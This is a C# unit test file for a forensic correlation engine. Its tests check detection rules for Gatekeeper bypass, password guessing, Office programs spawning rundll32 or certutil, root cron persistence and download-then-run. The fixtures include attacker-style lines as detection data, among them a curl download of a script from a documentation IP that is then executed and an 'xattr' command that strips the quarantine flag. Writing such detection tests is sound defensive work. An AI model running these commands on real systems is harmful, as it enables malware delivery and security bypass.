using ForenSight.Core;
using ForenSight.Modules.Common;
using Xunit;
using static ForenSight.Tests.Functional.CorrelationKit;

namespace ForenSight.Tests.Functional;

/// <summary>P5 follow-ups 2-8: keyed folder lookups, bundle-id join, browser account, login loopback, document interpreters, cron helper, strict undated rule, macOS-only /private fold.</summary>
public sealed class CorrelationP5FollowupTests
{
    private static readonly DateTime T0 = new(2026, 10, 2, 9, 0, 0, DateTimeKind.Utc);
    private static string L(int min) => T0.AddMinutes(min).ToString("yyyy-MM-ddTHH:mm:ss.fffffffzzz");
    private static string LS(int sec) => T0.AddSeconds(sec).ToString("yyyy-MM-ddTHH:mm:ss.fffffffzzz");
    private static Fact Lx(string sub, params (string K, string V)[] f) => Mod("linux.artifacts", sub, f);
    private static Fact Mc(string sub, params (string K, string V)[] f) => Mod("macos.artifacts", sub, f);
    private static bool Fires(IEnumerable<Fact> facts, string rule) => Findings(Run(facts), rule).Count == 1;
    private static Fact Flag(string path) => Finding("analyzers.keywordhash", "Hash Match", Severity.High, ("path", path), ("matchedValue", "ab12"));
    private static Fact CloudRoot(string root) => Mod("crossplatform.filecategory", "Cloud-Sync", ("record_type", "installed item"), ("app", "Dropbox"), ("path", root));

    // ---- 2: keyed folder lookups ------------------------------------------------------------------------------

    [Fact]
    public void Pathrel_finds_the_one_enclosing_folder_among_many_and_ignores_lookalikes()
    {
        var roots = Enumerable.Range(0, 800).Select(i => CloudRoot($"/home/u{i}/Dropbox")).ToList();
        var hit = Findings(Run(roots.Append(Flag("/home/u700/Dropbox/plans/deep/a.txt"))), "COR-CLOUDHIT-01");
        var f = Assert.Single(hit);
        Assert.Contains("/home/u700/Dropbox", f.Fields["steps"]);
        Assert.Empty(Findings(Run(roots.Append(Flag("/home/u700/Dropboxes/a.txt"))), "COR-CLOUDHIT-01"));   // a prefix of the text is not a folder
        Assert.Empty(Findings(Run(roots.Append(Flag("/home/u900/Dropbox/a.txt"))), "COR-CLOUDHIT-01"));
    }

    [Fact]
    public void Pathrel_inside_prev_indexes_children_under_each_folder_above_them()
    {
        Fact Vm(string cfg) => Mod("crossplatform.filecategory", "Virtual Machine Apps", ("record_type", "vm inventory"), ("hypervisor", "VirtualBox"), ("vm_name", "vm1"), ("config_path", cfg));
        Fact Disk(string p) => Mod("crossplatform.filecategory", "Virtual Machine Disk Files", ("path", p));
        Assert.True(Fires(new[] { Vm("/home/raj/vms/vm1/vm1.vbox"), Disk("/home/raj/vms/vm1/snap/deep/d.vdi") }, "COR-HIDDENVM-01"));
        Assert.False(Fires(new[] { Vm("/home/raj/vms/vm1/vm1.vbox"), Disk("/home/raj/vms/vm10/d.vdi") }, "COR-HIDDENVM-01"));
    }

    // ---- 3: Gatekeeper app-ran branch on a bundle id ----------------------------------------------------------

    private static Fact Hist(string cmd) => Lx("Shell Command History", ("shell", "zsh"), ("sequence", "1"), ("command", cmd), ("timestamp_utc", L(0)), ("source_file", "/Users/raj/.zsh_history"));
    private static Fact Usage(string bundle, string? app) => Mc("App Usage", app is null ? new[] { ("bundle_id", bundle), ("start_utc", L(5)) } : new[] { ("bundle_id", bundle), ("app", app), ("start_utc", L(5)) });

    [Fact]
    public void Gatekeeper_an_unrecognised_bundle_id_joins_by_its_last_segment()
    {
        const string cmd = "xattr -dr com.apple.quarantine /Users/raj/Downloads/ForensicTool.app";
        Assert.True(Fires(new[] { Hist(cmd), Usage("com.acme.ForensicTool", null) }, "COR-GATEKEEPER-01"));
        Assert.False(Fires(new[] { Hist(cmd), Usage("com.acme.OtherTool", null) }, "COR-GATEKEEPER-01"));
        Assert.False(Fires(new[] { Hist(cmd), Usage("ForensicTool", null) }, "COR-GATEKEEPER-01"));   // not reverse-DNS shaped
    }

    [Fact]
    public void Gatekeeper_a_recognised_app_still_joins_by_its_friendly_name()
    {
        Assert.True(Fires(new[] { Hist("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app"), Usage("com.acme.Zzz", "Foo") }, "COR-GATEKEEPER-01"));
        Assert.Equal("foo", JoinKeys.BundleStem("com.acme.Foo"));
        Assert.Null(JoinKeys.BundleStem("com.acme"));
        Assert.Null(JoinKeys.BundleStem(null));
    }

    [Fact]
    public void Gatekeeper_an_item_under_an_os_folder_is_not_an_anchor()
    {
        Assert.False(Fires(new[] { Hist("xattr -dr com.apple.quarantine /System/Applications/Foo.app"), Usage("com.acme.Foo", null) }, "COR-GATEKEEPER-01"));
        Assert.True(Fires(new[] { Hist("xattr -dr com.apple.quarantine /usr/local/Foo.app"), Usage("com.acme.Foo", null) }, "COR-GATEKEEPER-01"));   // /usr/local is the user's, not Apple's
        Assert.True(Fires(new[] { Hist("xattr -dr com.apple.quarantine /Applications/Foo.app"), Usage("com.acme.Foo", null) }, "COR-GATEKEEPER-01"));
    }

    // ---- 4: browser profile of one account --------------------------------------------------------------------

    private static Fact Missing(string home) => Mod("crossplatform.browser", "Sites Missing From History", ("browser", "Chrome"), ("profile", "Default"), ("home_folder", home), ("host", "a.test"), ("url", "https://a.test/"));
    private static Fact Recovered(string home) => Mod("crossplatform.browser", "Deleted History (Recovered)", ("browser", "Chrome"), ("profile", "Default"), ("home_folder", home), ("url", "https://b.test/"), ("visit_time_utc", L(-30)));

    [Fact]
    public void Browserwipe_a_profile_named_default_in_two_accounts_is_two_profiles()
    {
        Assert.True(Fires(new[] { Missing("raj"), Recovered("raj") }, "COR-BROWSERWIPE-01"));
        Assert.False(Fires(new[] { Missing("raj"), Recovered("bob") }, "COR-BROWSERWIPE-01"));
    }

    // ---- 5: login loopback ------------------------------------------------------------------------------------

    [Fact]
    public void Pwguess_wtmp_btmp_logins_from_this_host_fire_and_a_different_source_does_not()
    {
        Fact Bad(int sec, string ip = "127.0.0.1") => Lx("Auth / Logons (wtmp/btmp/utmp)", ("source", "btmp"), ("type", "LOGIN_PROCESS"), ("user", "p5guess"), ("remote_ip", ip), ("timestamp_utc", LS(sec)));
        Fact Good(string ip) => Lx("Auth / Logons (wtmp/btmp/utmp)", ("source", "wtmp"), ("type", "USER_PROCESS"), ("user", "p5guess"), ("remote_ip", ip), ("timestamp_utc", LS(200)));
        Assert.True(Fires(Enumerable.Range(0, 8).Select(i => Bad(i * 10)).Append(Good("127.0.0.1")), "COR-PWGUESS-01"));
        Assert.False(Fires(Enumerable.Range(0, 8).Select(i => Bad(i * 10)).Append(Good("203.0.113.9")), "COR-PWGUESS-01"));
    }

    [Fact]
    public void Pwguess_auditd_logins_from_this_host_fire()
    {
        Fact Aud(int sec, string outcome) => Lx("Audit Log (auditd)", ("event_type", "login"), ("user_account", "p5guess"), ("outcome", outcome), ("remote_addr", "127.0.0.1"), ("timestamp_utc", LS(sec)));
        Assert.True(Fires(Enumerable.Range(0, 8).Select(i => Aud(i * 10, "Failed")).Append(Aud(200, "Success")), "COR-PWGUESS-01"));
        Assert.False(Fires(Enumerable.Range(0, 8).Select(i => Aud(i * 10, "Failed")), "COR-PWGUESS-01"));
    }

    [Fact]
    public void Pwguess_macos_unified_log_ssh_logins_from_this_host_fire()
    {
        Fact Ul(int sec, string ev, string addr) => Mc("Unified Logs", ("event", ev), ("user_account", "p5guess"), ("remote_address", addr), ("event_time", LS(sec)));
        Assert.True(Fires(Enumerable.Range(0, 8).Select(i => Ul(i * 10, "SSH Login Failed", "127.0.0.1")).Append(Ul(200, "SSH Login", "127.0.0.1")), "COR-PWGUESS-01"));
        Assert.False(Fires(Enumerable.Range(0, 8).Select(i => Ul(i * 10, "SSH Login Failed", "127.0.0.1")).Append(Ul(200, "SSH Login", "198.51.100.7")), "COR-PWGUESS-01"));
    }

    [Theory]
    [InlineData("127.0.0.1")]
    [InlineData("::1")]
    [InlineData("::ffff:127.0.0.1")]
    public void Pwguess_windows_logons_from_this_host_fire_and_a_different_source_does_not(string loop)
    {
        string Tm(int sec) => T0.AddSeconds(sec).ToString("yyyy-MM-ddTHH:mm:ssZ");
        Fact Bad(int sec) => Evt("Logon Events", "4625", Tm(sec), ("data_TargetUserName", "p5guess"), ("data_IpAddress", loop));
        Fact Good(string ip) => Evt("Logon Events", "4624", Tm(200), ("data_TargetUserSid", Dom + "-1005"), ("data_TargetUserName", "p5guess"), ("data_LogonType", "3"), ("data_IpAddress", ip));
        Assert.True(Fires(Enumerable.Range(0, 8).Select(i => Bad(i * 10)).Append(Good(loop)), "COR-PWGUESS-01"));
        Assert.False(Fires(Enumerable.Range(0, 8).Select(i => Bad(i * 10)).Append(Good("10.0.0.9")), "COR-PWGUESS-01"));
    }

    [Theory]
    [InlineData("WIN10$")]
    [InlineData("SYSTEM")]
    [InlineData("LOCAL SERVICE")]
    [InlineData("NETWORK SERVICE")]
    [InlineData("ANONYMOUS LOGON")]
    [InlineData("DWM-1")]
    [InlineData("UMFD-0")]
    public void Pwguess_a_windows_loopback_guess_against_a_machine_or_service_account_is_no_finding(string account)
    {
        string Tm(int sec) => T0.AddSeconds(sec).ToString("yyyy-MM-ddTHH:mm:ssZ");
        Fact Bad(int sec) => Evt("Logon Events", "4625", Tm(sec), ("data_TargetUserName", account), ("data_IpAddress", "127.0.0.1"));
        Fact Good() => Evt("Logon Events", "4624", Tm(200), ("data_TargetUserName", account), ("data_LogonType", "3"), ("data_IpAddress", "127.0.0.1"));
        Assert.False(Fires(Enumerable.Range(0, 8).Select(i => Bad(i * 10)).Append(Good()), "COR-PWGUESS-01"));
        Fact BadRemote(int sec) => Evt("Logon Events", "4625", Tm(sec), ("data_TargetUserName", account), ("data_IpAddress", "10.0.0.9"));
        Fact GoodRemote() => Evt("Logon Events", "4624", Tm(200), ("data_TargetUserName", account), ("data_LogonType", "3"), ("data_IpAddress", "10.0.0.9"));
        Assert.True(Fires(Enumerable.Range(0, 8).Select(i => BadRemote(i * 10)).Append(GoodRemote()), "COR-PWGUESS-01"));   // non-loopback behaviour is unchanged
    }

    // ---- 6: document program interpreters ---------------------------------------------------------------------

    private static Fact Proc(string parent, string child) =>
        Evt("Process Execution", "4688", T0.ToString("yyyy-MM-ddTHH:mm:ssZ"), ("data_ParentProcessName", parent), ("data_NewProcessName", child), ("data_SubjectUserSid", Dom + "-1001"), ("data_CommandLine", child));

    [Theory]
    [InlineData(@"C:\Windows\System32\rundll32.exe")]
    [InlineData(@"C:\Windows\System32\regsvr32.exe")]
    [InlineData(@"C:\Windows\System32\certutil.exe")]
    [InlineData(@"C:\Python311\python.exe")]
    [InlineData(@"C:\Strawberry\perl\bin\perl.exe")]
    public void Docprog_the_added_interpreters_started_by_an_office_program_fire(string child) =>
        Assert.True(Fires(new[] { Proc(@"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", child) }, "COR-DOCPROG-01"));

    [Theory]
    [InlineData(@"C:\Windows\explorer.exe", @"C:\Python311\python.exe")]
    [InlineData(@"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"C:\Windows\System32\notepad.exe")]
    public void Docprog_a_non_document_parent_or_a_non_interpreter_child_does_not_fire(string parent, string child) =>
        Assert.False(Fires(new[] { Proc(parent, child) }, "COR-DOCPROG-01"));

    // ---- 7: cron helper and the strict undated rule -----------------------------------------------------------

    [Theory]
    [InlineData("*/5 * * * * root /tmp/x", true, "/tmp/x", "root")]
    [InlineData("@reboot bob /tmp/y", true, "/tmp/y", "bob")]
    [InlineData("@reboot /tmp/y", false, "/tmp/y", null)]
    [InlineData("*/5 * * * * /tmp/x", false, "/tmp/x", null)]
    [InlineData("PATH=/usr/bin", true, null, null)]
    [InlineData("* * * * * root", true, null, null)]
    [InlineData("", false, null, null)]
    public void Cron_command_and_user_share_one_split(string entry, bool user, string? cmd, string? who)
    {
        Assert.Equal(cmd, JoinKeys.CronCommand(entry, user));
        Assert.Equal(who, JoinKeys.CronUser(entry, user));
    }

    [Fact]
    public void Rootcron_an_account_only_link_never_reaches_an_undated_jump_to_root()
    {
        var xdg = Lx("Persistence (XDG autostart)", ("name", "Updater"), ("exec", "/tmp/.h"), ("autostart_enabled", "true"), ("source_file", "/home/raj/.config/autostart/u.desktop"));
        Fact Sudo(bool dated) => Lx("Auth / Logons (journald)", dated
            ? new[] { ("event_type", "sudo"), ("user", "raj"), ("detail", "/usr/bin/id"), ("elevated_to", "root"), ("process", "sudo"), ("timestamp_utc", L(5)), ("raw_line", "raj : USER=root ; COMMAND=/usr/bin/id") }
            : new[] { ("event_type", "sudo"), ("user", "raj"), ("detail", "/usr/bin/id"), ("elevated_to", "root"), ("process", "sudo"), ("raw_line", "raj : USER=root ; COMMAND=/usr/bin/id") });
        Assert.True(Fires(new[] { xdg, Sudo(true) }, "COR-ROOTCRON-01"));
        Assert.False(Fires(new[] { xdg, Sudo(false) }, "COR-ROOTCRON-01"));
    }

    // ---- 8: /private is an alias only on a Mac scan -----------------------------------------------------------

    [Fact]
    public void Private_tmp_folds_to_tmp_only_when_the_scan_came_from_a_mac()
    {
        Fact H(string c) => Lx("Shell Command History", ("shell", "bash"), ("sequence", "1"), ("command", c), ("source_file", "/home/raj/.bash_history"));
        var pair = new[] { H("curl -o /private/tmp/p.sh http://203.0.113.9/p.sh"), H("/tmp/p.sh") };
        Assert.False(Fires(pair, "COR-SHELLDLRUN-01"));
        Assert.True(Fires(pair.Append(Mc("App Usage", ("app", "Foo"), ("start_utc", L(0)))), "COR-SHELLDLRUN-01"));
        Assert.Equal("/private/tmp/x", JoinKeys.PathKey("/private/tmp/x"));
        Assert.Equal("/tmp/x", JoinKeys.MacAlias("/private/tmp/x"));
    }
}
